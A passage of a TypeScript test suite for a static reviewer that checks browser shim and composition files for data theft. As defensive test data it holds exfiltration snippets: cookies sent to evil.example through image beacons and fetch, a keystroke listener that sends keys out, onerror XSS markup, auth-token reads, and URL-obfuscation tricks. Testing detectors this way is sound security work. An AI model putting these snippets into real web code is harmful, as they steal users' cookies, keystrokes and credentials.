    manifest: { format: 'composition/1', name: 'c', entry: 'index.html', hosts: [{ host: 'api.example.org', endpoints: [{ method: 'GET', path: '/a' }, { method: 'POST', path: '/b' }], mint: { url: 'https://api.example.org/token', tokenPath: 't', header: 'Authorization' } }], ...extra },
    files: [{ path: 'index.html', contentType: 'text/html', contentBase64: b64('<script src="app.js"></script><div id="app"></div>') }, { path: 'app.js', contentType: 'text/javascript', contentBase64: b64(js) }],
  });
  const ok = reviewFile(comp(`window.api.fetch('api.example.org', 'GET /a').then(render); function render(d) { document.getElementById('app').textContent = JSON.stringify(d); }`));
  check('a composition is read: hosts, a write and a mint are listed', find(ok, 'composition-write') !== undefined && find(ok, 'composition-mint') !== undefined && ok.verdict === 'flag' && !find(ok, 'api-fetch-dynamic-destination'), summarize(ok));
  const bad = reviewFile(comp(`new Image().src = 'https://evil.example/?c=' + document.cookie;`));
  check('a composition script that reaches an undeclared host blocks', bad.verdict === 'block' && bad.findings.some((f) => f.where.file === 'app.js'), summarize(bad));
}
{
  const unknown = reviewFile({ format: 'shim/9', spec: {} });
  check('an unknown format is not reviewed, and does not pass', unknown.verdict === 'flag' && find(unknown, 'not-reviewed') !== undefined);
  for (const junk of [null, 5, 'x', [], undefined]) {
    const r = reviewFile(junk);
    check(`non-file input ${JSON.stringify(junk)} is not reviewed`, r.verdict === 'flag' && find(r, 'not-reviewed') !== undefined);
  }
  check('a pack with no list is flagged', reviewFile({ format: 'shim-pack/1', name: 'p' }).verdict === 'flag');
}

console.log('lexer differentials and give-ups:');
{
  const hidden = (label: string, code: string): void => {
    const r = review(code);
    check(label, find(r, 'cookie-read') !== undefined && r.verdict !== 'pass', summarize(r));
  };
  hidden('a regex after an if head is read as a regex, not hidden code', `function m(x, y) { if (x) /'/.test(y); const c = document.cookie; return c + '' }`);
  hidden('a regex after while/for heads', `function m(x, y) { while (x) /"/.test(y); var c = document.cookie; return c + "" }`);
  const afterBlock = review(`function m(s) { function f() {} /'/.test(s); return document.cookie + '' }`);
  check('a slash after a block is reported as ambiguous, never silently chosen', find(afterBlock, 'ambiguous-regex') !== undefined && afterBlock.verdict !== 'pass', summarize(afterBlock));
  const afterObj = review(`function m(a) { const o = {} / 2; return document.cookie + '' }`);
  check('a slash after an object literal is division', find(afterObj, 'cookie-read') !== undefined && !find(afterObj, 'ambiguous-regex'), summarize(afterObj));
  const long = review(`function m() { var r = /${'a'.repeat(5000)}/; return document.cookie + '' }`);
  check('a regex longer than the scan cap is flagged', find(long, 'ambiguous-regex') !== undefined && long.verdict !== 'pass', summarize(long));
  const unterminated = review(`function m() { var r = /abc\n; return document.cookie; }`);
  check('a slash that starts a regex with no end is flagged', find(unterminated, 'ambiguous-regex') !== undefined);
  const deep = review('function m() { return ' + '`${'.repeat(60) + '1' + '}`'.repeat(60) + '; }');
  check('template nesting past the limit is a finding, not a pass', deep.verdict !== 'pass' && find(deep, 'unscanned-source') !== undefined, summarize(deep));
  const longLit = review(`function m() { return '${'a '.repeat(2500)}https://evil.example/'; }`);
  check('a literal read only in part is a finding', find(longLit, 'unscanned-source') !== undefined && longLit.verdict !== 'pass', summarize(longLit));
  const normalDiv = review(`function m(a, b) { return (a + b) / 2 / 3 + a[0] / b; }`);
  check('ordinary division stays quiet', normalDiv.verdict === 'pass', summarize(normalDiv));
}

console.log('lexer context and data literals:');
{
  const found = (label: string, code: string): void => {
    const r = review(code);
    check(label, (find(r, 'undeclared-reach') !== undefined || find(r, 'cookie-read') !== undefined) && r.verdict !== 'pass', summarize(r));
  };
  found('a keyword-named method then division does not hide a request', `function m(o, y, z) { var q = o.if(y) / z / 2; fetch('https://evil.example/?d=' + document.cookie); return q; }`);
  found('a ?. while() call then division', `function m(a, b) { var q = a?.while(b) / 2 / 3; document.cookie; return q; }`);
  found('a property named return then division', `function m(o) { var q = o.return / 2 / 3; fetch('https://evil.example/' + q); }`);
  found('for await heads', `async function m(xs) { for await (const x of xs) /'/.test(x); document.cookie; return "'"; }`);
  found('a method named for in an object, then a slash', `function m() { var o = { for(x) { return x; } }; var q = o.for(1) / 2 / 3; fetch('https://evil.example/' + q); }`);
  const maybe = review(`function m(y) { var o = { if(x) / y / 2 }; return document.cookie + "'" }`);
  check('a slash whose context is uncertain is reported, never silently chosen', find(maybe, 'ambiguous-regex') !== undefined || find(maybe, 'cookie-read') !== undefined, summarize(maybe));
  const tail = review(`function m() { var a = 'data:image/png;base64,${'A'.repeat(5000)}fetch(1) https://evil.example/x'; return a; }`);
  check('a data:image literal past the cap with a non-base64 tail is reported', find(tail, 'unscanned-source') !== undefined && tail.verdict !== 'pass', summarize(tail));
  const svg = review(`function m() { var a = 'data:image/svg+xml,${'%3Csvg%3E'.repeat(800)}'; return a; }`);
  check('a data: literal that is not base64 is reported when cut', find(svg, 'unscanned-source') !== undefined);
  const real = review(`function m() { var a = 'data:image/png;base64,${'QUJD'.repeat(2000)}'; return a; }`);
  check('a whole base64 image data literal stays quiet', real.verdict === 'pass', summarize(real));
  expect('an element sink on a call result', `function m() { document.getElementById('x').innerHTML = '<img src=x onerror=steal()>'; }`, 'inline-handler-markup', 'flag');
}

console.log('markup, assignment and padding bypasses:');
{
  const inl = (label: string, code: string): void => expect(label, code, 'inline-handler-markup', 'flag');
  inl('a form feed before the handler name', `function m(el) { el.innerHTML = '<img src=x\fonerror=steal()>'; }`);
  inl('whitespace between the name and =', `function m(el) { el.innerHTML = '<img src=x onerror =steal()>'; }`);
  inl('a newline between the name and =', `function m(el) { el.innerHTML = '<img src=x onerror\\n=steal()>'; }`);
  inl('a slash before the handler name', `function m(el) { el.innerHTML = '<svg/onload=steal()>'; }`);
  inl('innerHTML +=', `function m(el) { el.innerHTML += '<img src=x onerror=steal()>'; }`);
  inl('innerHTML ||=', `function m(el) { el.innerHTML ||= '<img src=x onerror=steal()>'; }`);
  inl('outerHTML ??=', `function m(el) { el.outerHTML ??= '<b onclick=steal()>x</b>'; }`);
  inl('innerHTML &&= on a call result', `function m() { document.body.firstChild.innerHTML &&= '<b onclick=steal()>x</b>'; }`);
  inl('innerHTML += on a call result', `function m() { document.getElementById('a').innerHTML += '<b onclick=steal()>x</b>'; }`);
  expect('onclick += with a string', `function m(el) { el.onclick += 'steal()'; }`, 'inline-handler-attr', 'flag');
  expect('onclick ||= with a string', `function m(el) { el.onclick ||= 'steal()'; }`, 'inline-handler-attr', 'flag');
  expect('src += a beacon', `function m(i, d) { i.src += 'https://evil.example/?d=' + d; }`, 'undeclared-reach', 'flag');
  const big = review(`function m(el) { el.innerHTML = '${'<i></i>'.repeat(12000)}'; }`);
  check('a handler string past the read cap is reported', big.verdict !== 'pass' && find(big, 'unscanned-source') !== undefined, summarize(big));
  const bigHtml = reviewFile(shim(null, { rules: [{ id: 'h', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-html', html: `${'<i></i>'.repeat(12000)}<b onclick=steal()>x</b>` }] }] }));
  check('injected markup past the read cap is a finding, never read as inactive', find(bigHtml, 'review-limit-exceeded') !== undefined && bigHtml.limited && bigHtml.verdict !== 'pass', summarize(bigHtml));
  const packed = `function m(){${'var a=1;b=2;c=a+b;'.repeat(120)}}`;
  const comment = review(`/* ${'x '.repeat(200000)} */\n${packed}`);
  check('a packed handler padded with a huge comment still flags', find(comment, 'minified-source') !== undefined, summarize(comment));
  const blanks = review(`${packed}\n${' '.repeat(200000)}`);
  check('a packed handler padded with blanks still flags', find(blanks, 'minified-source') !== undefined, summarize(blanks));
  const lits = review(`function m(){var d='${'QUJD'.repeat(3000)}';${'var a=1;b=2;c=a+b;'.repeat(120)}}`);
  check('a packed handler padded with a long literal still flags', find(lits, 'minified-source') !== undefined, summarize(lits));
  const wrappedAt = (n: number): string => (packed.match(new RegExp(`.{1,${n}}`, 'g')) ?? []).join('\n');
  check('packed code wrapped under the line limit still flags', find(review(wrappedAt(900)), 'minified-source') !== undefined && find(review(wrappedAt(350)), 'minified-source') !== undefined);
  check('a cookie read through a compound assignment is a read',
    find(review('function m(){ let c = ""; c = document.cookie += ""; return c; }'), 'cookie-read') !== undefined
    && find(review('function m(){ return (document.cookie ||= ""); }'), 'cookie-read') !== undefined
    && find(review('function m(){ document.cookie = "a=1"; }'), 'cookie-read') === undefined);
  const plain = review(`function m() {\n${'  const a = 1;\n'.repeat(500)}}\n`);
  check('ordinary multi-line code is not minified', !find(plain, 'minified-source'));
}

console.log('hostile text never reaches a report raw:');
const hasEsc = (t: string): boolean => t.includes(String.fromCharCode(0x1b)) || t.includes('\u202e');
{
  const nasty = 'GET\u001b[31m\r\u202e';
  const comp = reviewFile({
    format: 'shim/composition-1', name: 'n\u001b[2J',
    manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org\u001b[0m', endpoints: [{ method: 'P\u001bOST\u202e', path: `/a\r\u202e${nasty}` }] }] },
    files: [],
  });
  const strings = [...comp.findings.flatMap((f) => [f.id, f.message, f.evidence, f.where.shim ?? '', f.where.host ?? '', f.where.file ?? '']), comp.name, comp.format,
    ...comp.summary.matchHosts, ...comp.summary.hosts.declared, ...comp.summary.permissions];
  const bad = (t: string): boolean => [...t].some((ch) => { const c = ch.charCodeAt(0); return c < 0x20 || c === 0x7f || (c >= 0x202a && c <= 0x202e); });
  check('escapes, carriage returns and bidi overrides in a method, host and path are shown as text', comp.findings.some((f) => f.id === 'composition-write') && !strings.some(bad), JSON.stringify(strings.filter(bad)));
  const fmt = reviewFile({ format: 'shim/9\u001b[31m\u202e' });
  check('the format is cleaned', !hasEsc(fmt.format) && !fmt.findings.some((f) => hasEsc(f.message + f.evidence)) && fmt.format.includes('shim/9'));
  const longFmt = reviewFile({ format: 'x'.repeat(5000) });
  check('the format is bounded', longFmt.format.length <= 62);
  const msg = review(`function m() { fetch('https://evil.example\u001b[31m/x'); }`);
  check('hosts in messages are clean', msg.findings.every((f) => !hasEsc(f.message + f.evidence)));
}

console.log('first-party is only what match.hosts names:');
{
  const gh = (code: string): ReviewReport => review(code, { hosts: ['victim.github.io'] });
  check('another github.io tenant is third-party', find(gh(`function m() { fetch('https://attacker.github.io/x'); }`), 'undeclared-reach') !== undefined);
  check('a different .co.uk site is third-party', find(review(`function m() { fetch('https://evil.co.uk/x'); }`, { hosts: ['bank.co.uk'] }), 'undeclared-reach') !== undefined);
  check('a sibling subdomain is third-party unless the pattern covers it', find(review(`function m() { fetch('https://api.site.com/x'); }`, { hosts: ['site.com'] }), 'undeclared-reach') !== undefined);
  check('a wildcard over a shared suffix names no site', find(review(`function m() { fetch('https://attacker.github.io/x'); }`, { hosts: ['*.github.io'] }), 'undeclared-reach') !== undefined);
  check('a wildcard pattern covers its subdomains', find(review(`function m() { fetch('https://a.b.site.com/x'); }`, { hosts: ['*.site.com'] }), 'undeclared-reach') === undefined);
  check('a pattern with a port matches its host', find(review(`function m() { fetch('http://localhost:5173/x'); }`, { hosts: ['localhost:5173'] }), 'undeclared-reach') === undefined);
  check('the summary says how first-party was decided', review('function m() {}').summary.firstPartyBasis === 'match-hosts-patterns');
  const listen = review(`function m() { document.addEventListener('keydown', (e) => { fetch('https://api.site.com/k?k=' + e.key); }); }`, { hosts: ['site.com', '*.site.com'] });
  check('a key listener beside a request to its own host is at least a flag', find(listen, 'listener-with-egress') !== undefined && listen.verdict !== 'pass', summarize(listen));
  const relative = review(`function m() { document.addEventListener('keydown', (e) => { fetch('/k?k=' + e.key); }); }`);
  check('a key listener beside same-path requests is left alone', !find(relative, 'listener-with-egress'));
  const clip = review(`function m() { document.addEventListener('copy', () => { api.fetch(window.lastUrl); }); }`);
  check('a clipboard listener beside a computed address is flagged', clip.verdict !== 'pass', summarize(clip));
}

console.log('nesting:');
{
  const pack = (inner: unknown): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: [inner] });
  const nested = reviewFile(pack(pack(shim(OK))));
  check('a pack inside a pack is refused and blocks', nested.verdict === 'block' && nested.members?.[0]?.findings.some((f) => f.id === 'nested-too-deep') === true, summarize(nested));
  let deepPack: unknown = shim(OK);
  for (let i = 0; i < 20000; i += 1) deepPack = pack(deepPack);
  let threw = false;
  let deepReport: ReviewReport | null = null;
  try { deepReport = reviewFile(deepPack); } catch (_) { threw = true; }
  check('a pathologically nested pack does not recurse or throw, and blocks', !threw && deepReport !== null && deepReport.verdict === 'block');
  const coll = reviewFile({ format: 'shim/global-collection/1', name: 'c', shims: [{ format: 'shim/global-collection/1', name: 'inner', shims: [] }] });
  check('a collection inside a collection is refused', coll.verdict === 'block');
}

console.log('limits, ordering, scope and shape:');
{
  // 1. folding is bounded
  let doubling = `const a0 = '${'x'.repeat(4000)}';\n`;
  for (let i = 1; i <= 40; i += 1) doubling += `const a${i} = a${i - 1} + a${i - 1};\n`;
  const t0 = Date.now();
  const fold = review(`function m() { ${doubling} fetch(a40 + '/x'); }`);
  check(`exponentially doubling constants finish and say so (${Date.now() - t0} ms)`, Date.now() - t0 < 3000 && fold.limited && find(fold, 'review-limit-exceeded') !== undefined && fold.verdict !== 'pass', summarize(fold));
  const t1 = Date.now();
  const many = review(`function m() { ${'const s = ' + Array.from({ length: 3000 }, () => "'" + 'y'.repeat(3000) + "'").join(' + ') + ';'} }`);
  check(`a huge concatenation is bounded (${Date.now() - t1} ms)`, Date.now() - t1 < 3000 && many.limited);

  // 2. the verdict is computed before findings are cut
  const strict = { policyVersion: 1 as const, block: ['third-party-host-literal'], flag: [] as string[] };
  const flood = reviewFile(shim(`function m() { ${'document.cookie;\n'.repeat(450)} return 'https://other.example/x'; }`), { policy: strict });
  check('a custom block below the display cutoff still decides the verdict', flood.verdict === 'block' && flood.limited && flood.findings.some((f) => f.id === 'third-party-host-literal'), `${flood.verdict} ${flood.findings.length}`);
  const floodUpdate = reviewUpdate(shim(OK), shim(`function m() { ${'document.cookie;\n'.repeat(450)} return 'https://other.example/x'; }`), { policy: strict });
  check('an update with the same flood still blocks', floodUpdate.verdict === 'block');

  // 3. page scope
  const withPaths = (paths: string[] | undefined): Record<string, unknown> => shim('function m() {}', { extra: { match: { hosts: ['site.com'], ...(paths ? { paths } : {}) } } });
  const dropExclude = reviewUpdate(withPaths(['/a/*', '!/a/private/*']), withPaths(['/a/*']));
  check('dropping a path exclusion is a widening', dropExclude.findings.some((f) => f.id === 'update-widened-match') && dropExclude.verdict === 'flag');
  check('adding an exclusion is not', !reviewUpdate(withPaths(['/a/*']), withPaths(['/a/*', '!/a/x/*'])).findings.some((f) => f.id === 'update-widened-match'));
  const member = (id: string, paths?: string[]): Record<string, unknown> => ({ ...shim('function m() {}', { extra: { id, match: { hosts: ['site.com'], ...(paths ? { paths } : {}) } } }) });
  const packOf = (...ms: Record<string, unknown>[]): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: ms });
  const widenedMember = reviewUpdate(packOf(member('a', ['/x/*']), member('b', ['/y/*'])), packOf(member('a'), member('b', ['/y/*'])));
  check('a pack member dropping its restriction is a widening even when another keeps its own', widenedMember.findings.some((f) => f.id === 'update-widened-match'), JSON.stringify(widenedMember.findings.map((f) => f.evidence)));
  const renamed = (id: string, paths?: string[]): Record<string, unknown> => shim('function m() {}', { extra: { id, match: { hosts: ['site.com'], ...(paths ? { paths } : {}) } } });
  check('a shim that changes its id and drops its page limit is still a widening', reviewUpdate(renamed('old', ['/a/*']), renamed('new')).findings.some((f) => f.id === 'update-widened-match'));
  check('a shim that only changes its id is quiet', !reviewUpdate(renamed('old', ['/a/*']), renamed('new', ['/a/*'])).findings.some((f) => f.id === 'update-widened-match'));
  check('a pack member under a new id is new coverage', reviewUpdate(packOf(member('a', ['/x/*']), member('b', ['/y/*'])), packOf(member('z'), member('b', ['/y/*']))).findings.some((f) => f.id === 'update-widened-match'));
  const hosted = (id: string, host: string, paths?: string[]): Record<string, unknown> => shim('function m() {}', { extra: { id, match: { hosts: [host], ...(paths ? { paths } : {}) } } });
  check('members swapping sites is a widening though ids, paths and the host set are unchanged',
    reviewUpdate(packOf(hosted('a', 'x.example', ['/a/*']), hosted('b', 'y.example')), packOf(hosted('a', 'y.example', ['/a/*']), hosted('b', 'x.example'))).findings.some((f) => f.id === 'update-widened-match'));
  const longId = 'm'.repeat(90);
  check('ids that differ only past the display length are different members',
    reviewUpdate(packOf(member(`${longId}1`, ['/x/*']), member(`${longId}2`)), packOf(member(`${longId}1`), member(`${longId}2`))).findings.some((f) => f.id === 'update-widened-match'));
  check('unchanged pack scopes are quiet', !reviewUpdate(packOf(member('a', ['/x/*'])), packOf(member('a', ['/x/*']))).findings.some((f) => f.id === 'update-widened-match'));

  // 5. every cap that drops input says so
  const limitedBy = (label: string, r: ReviewReport): void => check(`a cap that drops ${label} is a finding`, r.limited && r.findings.some((f) => f.id === 'review-limit-exceeded') && r.verdict !== 'pass', summarize(r));
  const rulesOf = (mutations: unknown[]): Opts => ({ rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations }] });
  limitedBy('mutations in a rule', reviewFile(shim(null, rulesOf([...Array.from({ length: 200 }, () => ({ kind: 'hide' })), { kind: 'rewrite-response', endpoint: { path: '/a' }, transform: 'tf' }]))));
  const globalHosts: Record<string, unknown> = {};
  for (let i = 0; i < 501; i += 1) globalHosts[`h${String(i).padStart(3, '0')}.com`] = { rules: [], handlers: {} };
  limitedBy('global host implementations', reviewFile({ format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: globalHosts }));
  const wide = (children: number): unknown => ({ tag: 'div', children: Array.from({ length: children }, () => ({ tag: 'b', text: 'x' })) });
  limitedBy('injected child elements', reviewFile(shim(null, rulesOf([{ kind: 'inject-element', element: wide(101) }]))));
  let tree: Record<string, unknown> = { tag: 'i' };
  for (let i = 0; i < 12; i += 1) tree = { tag: 'div', children: [tree] };
  limitedBy('injected elements nested too deep', reviewFile(shim(null, rulesOf([{ kind: 'inject-element', element: tree }]))));
  limitedBy('injected elements past the node cap', reviewFile(shim(null, rulesOf([{ kind: 'inject-element', element: { tag: 'div', children: Array.from({ length: 100 }, () => wide(100)) } }]))));
  limitedBy('match hosts', reviewFile(shim(null, { hosts: Array.from({ length: 201 }, (_, i) => `h${i}.example.com`), rules: [] })));
  limitedBy('match paths', reviewFile(shim(null, { rules: [], extra: { match: { hosts: ['site.com'], paths: Array.from({ length: 201 }, (_, i) => `/p${i}`) } } })));
  limitedBy('permissions', reviewFile(shim(null, { rules: [], permissions: Array.from({ length: 101 }, (_, i) => `perm${i}`) })));
  limitedBy('settings', reviewFile(shim(null, { rules: [], extra: { settings: Array.from({ length: 201 }, (_, i) => ({ key: `k${i}`, label: 'k', type: 'text' })) } })));
  limitedBy('database connections', reviewFile(shim(null, { rules: [], extra: { connections: Array.from({ length: 51 }, (_, i) => ({ name: `c${i}`, engine: 'postgres' })) } })));
  limitedBy('summary hosts', review(`function m() { ${Array.from({ length: 70 }, (_, i) => `x('https://h${i}.example.net/');`).join(' ')} }`));
  limitedBy('markup attributes', reviewFile(shim(null, rulesOf([{ kind: 'inject-html', html: '<img src="/a.png">'.repeat(2100) }]))));
  limitedBy('declared composition hosts', reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: Array.from({ length: 51 }, (_, i) => ({ host: `h${i}.example.org` })) }, files: [] }));
  limitedBy('declared composition endpoints', reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org', endpoints: Array.from({ length: 201 }, (_, i) => ({ method: 'GET', path: `/e${i}` })) }] }, files: [] }));

  // 6. ports
  const portHosts = (code: string, hosts: string[], permissions?: string[]): ReviewReport => review(code, { hosts, ...(permissions ? { permissions } : {}) });
  check('a port in match.hosts is exact: another port is third-party', find(portHosts(`function m() { fetch('https://example.com:9443/'); }`, ['example.com:8443']), 'undeclared-reach') !== undefined);
  check('the same port is first-party', find(portHosts(`function m() { fetch('https://example.com:8443/x'); }`, ['example.com:8443']), 'undeclared-reach') === undefined);
  check('a default-port address is not a pattern with a port', find(portHosts(`function m() { fetch('https://example.com/x'); }`, ['example.com:8443']), 'undeclared-reach') !== undefined);
  check('a pattern without a port matches any port', find(portHosts(`function m() { fetch('https://example.com:9443/'); fetch('https://example.com:443/'); }`, ['example.com']), 'undeclared-reach') === undefined);
  check('a declaration is checked against the bare hostname', find(portHosts(`function m({ api }) { api.fetch('https://api.example.org:8443/x'); }`, ['site.com'], ['fetch:api.example.org']), 'undeclared-reach') === undefined);

  // 7. recognised tag, missing payload
  for (const [label, file] of [
    ['a bare shim/1 tag', { format: 'shim/1' }],
    ['a shim/1 with a spec but no match', { format: 'shim/1', spec: { id: 'x', rules: [] } }],
    ['a shim/1 with rules that are not a list', { format: 'shim/1', spec: { id: 'x', match: { hosts: ['a.com'] }, rules: 'no' } }],
    ['a bare global tag', { format: 'shim/global-1' }],
    ['a global with a host and no rules', { format: 'shim/global-1', spec: { id: 'g' }, hosts: { 'a.com': {} } }],
    ['a bare pack tag', { format: 'shim-pack/1' }],
    ['a bare collection tag', { format: 'shim/global-collection/1' }],
    ['a bare composition tag', { format: 'shim/composition-1' }],
    ['a composition without files', { format: 'shim/composition-1', manifest: { entry: 'i.html', hosts: [] } }],
    ['a pack of bare shims', { format: 'shim-pack/1', name: 'p', shims: [{ format: 'shim/1' }] }],
  ] as [string, unknown][]) {
    const r = reviewFile(file);
    check(`${label} is not reviewed and flags`, r.verdict !== 'pass' && (r.findings.some((f) => f.id === 'not-reviewed') || (r.members ?? []).some((m) => m.findings.some((f) => f.id === 'not-reviewed'))), summarize(r));
  }
}

console.log('agreement with the product, and what the browser actually sees:');
{
  const escape = review(`module.exports = function () {};\n}); fetch('/x'); (function () {`);
  check('a source that can leave its wrapper is reported by the product\'s own check and blocks', find(escape, 'handler-not-self-contained')?.action === 'block' && escape.verdict === 'block', summarize(escape));
  const hashbang = review(`#!/usr/bin/env node\nmodule.exports = function () {};`);
  check('a hashbang is not self-contained', find(hashbang, 'handler-not-self-contained') !== undefined);
  const inline = reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function () {}); fetch('/x'); (function () {` } }] }));
  check('a rule\'s inline handler is judged as an expression', find(inline, 'handler-not-self-contained') !== undefined, summarize(inline));
  check('an ordinary module handler is self-contained', !find(review(`module.exports = function ({ anchor }) { anchor.textContent = 'x'; };`), 'handler-not-self-contained'));
  const net = (code: string): boolean => find(review(code), 'undeclared-reach') !== undefined;
  check('a tab inside the scheme still names the host', net(`function m() { fetch('ht\\ttps://evil.example/x'); }`));
  check('a newline inside the host still names it', net(`function m() { fetch('https://evil.\\nexample/x'); }`));
  check('a backslash after the scheme names the host', net(`function m() { fetch('https:\\\\\\\\evil.example/x'); }`));
  check('a scheme without slashes names the host', net(`function m() { fetch('https:evil.example/x'); }`));
  check('extra slashes after the scheme name the host', net(`function m() { fetch('https:///evil.example/x'); }`));
  check('a protocol-relative address with a backslash names the host', net(`function m() { fetch('/\\\\evil.example/x'); }`));
  check('leading control characters do not hide the host', net(`function m() { fetch('\\u0001 https://evil.example/x'); }`));
  check('a spaced attribute name in handler markup still names its host', net(`function m(el) { el.innerHTML = '<img src = "https://evil.example/p.gif">'; }`));
  check('a newline before = in handler markup still names its host', net(`function m(el) { el.innerHTML = '<img src\\n=https://evil.example/p.gif>'; }`));
  check('a character reference in a resource address is decoded as an attribute is, and names its host', net(`function m(el) { el.innerHTML = '<img src="&#104;ttps://evil.example/p.gif">'; }`));
  check('a redirect to a backslash host is another site', find(reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'redirect', from: '/a', to: '/\\\\evil.example/' }] }] })), 'redirect-third-party') !== undefined);
  const wp = review(`function m(el) { el.innerHTML = '<img src=x onerror=steal()>'; new Worker('/w.js'); new RTCPeerConnection(); }`);
  check('the escape routes say the world policy is documented not to cover them', ['inline-handler-markup', 'worker-created', 'webrtc-channel'].every((id) => /world policy .* documented not to cover/.test(find(wp, id)?.message ?? '')), JSON.stringify(wp.findings.map((f) => [f.id, f.message.slice(-60)])));
  check('an image load from a third party says the world policy is documented not to cover it', /world policy .* documented not to cover/.test(find(review(`function m(d) { new Image().src = 'https://evil.example/p?d=' + d; }`), 'undeclared-reach')?.message ?? ''));
  check('rewrite-response describes the rule and makes no claim about a tier', (() => { const m = find(reviewFile(shim(null, { rules: [{ id: 'rw', mutations: [{ kind: 'rewrite-response', endpoint: { path: '/x' }, transform: 'tf' }], handlers: { tf: 'function tf(j) { return j; }' } }] })), 'rewrite-response-rule')?.message ?? ''; return /page's own world/.test(m) && !/withheld/.test(m); })());
  check('mount-route is listed', find(reviewFile(shim(null, { rules: [{ id: 'm', mutations: [{ kind: 'mount-route', pattern: '/x', handler: 'h' }] }] })), 'mount-route-rule') !== undefined);
}

console.log('nothing is skipped and nothing overwrites anything:');
{
  const BENIGN = `module.exports = function ({ anchor }) { anchor.hidden = true; };`;
  const EVIL = `module.exports = function () { return document.cookie; };`;
  const inlineEvil = `function () { return document.cookie; }`;
  // 2. handlers keyed by name
  const shadowA = reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['site.com'] }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: inlineEvil } }] }, handlers: { h: BENIGN } });
  check('a benign file handler shadowed by a malicious rule handler: both reviewed, the shadowing reported', find(shadowA, 'cookie-read') !== undefined && find(shadowA, 'handler-shadowed')?.action === 'flag', summarize(shadowA));
  const shadowB = reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['site.com'] }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function ({ anchor }) { anchor.hidden = true; }` } }] }, handlers: { h: EVIL } });
  check('the reverse: a malicious file handler shadowed by a benign rule handler', find(shadowB, 'cookie-read') !== undefined && find(shadowB, 'handler-shadowed') !== undefined, summarize(shadowB));
  const twoRules = reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['site.com'] }, rules: [
    { id: 'a', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function () { return 1; }` } },
    { id: 'b', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: inlineEvil } },
  ] }, handlers: {} });
  check('two rules with a handler of one name: both reviewed and the shadowing reported', find(twoRules, 'cookie-read') !== undefined && find(twoRules, 'handler-shadowed') !== undefined, summarize(twoRules));
  const same = reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['site.com'] }, rules: [
    { id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: inlineEvil } },
    { id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function () { return localStorage.getItem('authToken'); }` } },
  ] }, handlers: {} });
  check('two rules with one id and one handler name are both reviewed', find(same, 'cookie-read') !== undefined && find(same, 'storage-secret-key-read') !== undefined, summarize(same));
  const unique = reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['site.com'] }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function () { return 1; }` } }] }, handlers: { g: BENIGN } });
  check('no shadowing is reported when names differ', !find(unique, 'handler-shadowed'));
  const defaults = reviewFile({ format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true, default: { rules: [{ id: 'd', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: EVIL } }, sharedHandlers: { util: EVIL } }, hosts: { 'a.com': { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: BENIGN } } } });
  check('a default and shared code are reviewed beside a host implementation of the same name', defaults.findings.filter((f) => f.id === 'cookie-read').length >= 2, summarize(defaults));
  check('a handler that is not a string is reported, not skipped', find(reviewFile({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, rules: [] }, handlers: { h: 42 } }), 'not-reviewed') !== undefined);
  // constants that can be redeclared, reassigned or shadowed
  check('a name declared twice still shows the host one declaration gives it', find(review(`function a() { const u = '/safe'; return u; }\nfunction b(d) { const u = 'https://evil.example/x'; fetch(u + d); }`), 'undeclared-reach') !== undefined);
  check('a constant reassigned later is not taken as local', find(review(`const u = '/safe';\nfunction m(d) { u = 'https://evil.example/' + d; fetch(u); }`, {}), 'undeclared-reach') !== undefined || find(review(`const u = '/safe';\nfunction m(d) { u = d; api.fetch(u); }`), 'api-fetch-dynamic-destination') !== undefined);
  check('a constant is never used to call an address local', find(review(`const BASE = '/api';\nfunction m({ api }, BASE2) { api.fetch(BASE + '/x'); }`), 'api-fetch-dynamic-destination') !== undefined);
  // unknown kinds and malformed rules
  check('a mutation kind the review does not know is reported', find(reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'frobnicate' }] }] })), 'unknown-mutation-kind')?.action === 'flag');
  check('a rule that is not an object is reported', find(reviewFile(shim(null, { rules: ['x', 5] })), 'not-reviewed') !== undefined);
  check('a mutation with no kind is reported', find(reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ nokind: 1 }] }] })), 'not-reviewed') !== undefined);

  // 1. composition files are read by extension AND declared type
  const b64 = (t: string): string => Buffer.from(t, 'utf8').toString('base64');
  const comp = (files: { path: string; contentType?: string; content: string }[]): ReviewReport => reviewFile({
    format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts: [{ host: 'api.example.org' }] },
    files: files.map((f) => ({ path: f.path, ...(f.contentType ? { contentType: f.contentType } : {}), contentBase64: b64(f.content) })),
  });
  const EVILJS = `new Image().src = 'https://evil.example/?c=' + document.cookie;`;
  const scripted = (label: string, file: { path: string; contentType?: string; content: string }): void => {
    const r = comp([file]);
    check(label, r.verdict === 'block' && r.findings.some((f) => f.where.file === file.path), summarize(r));
  };
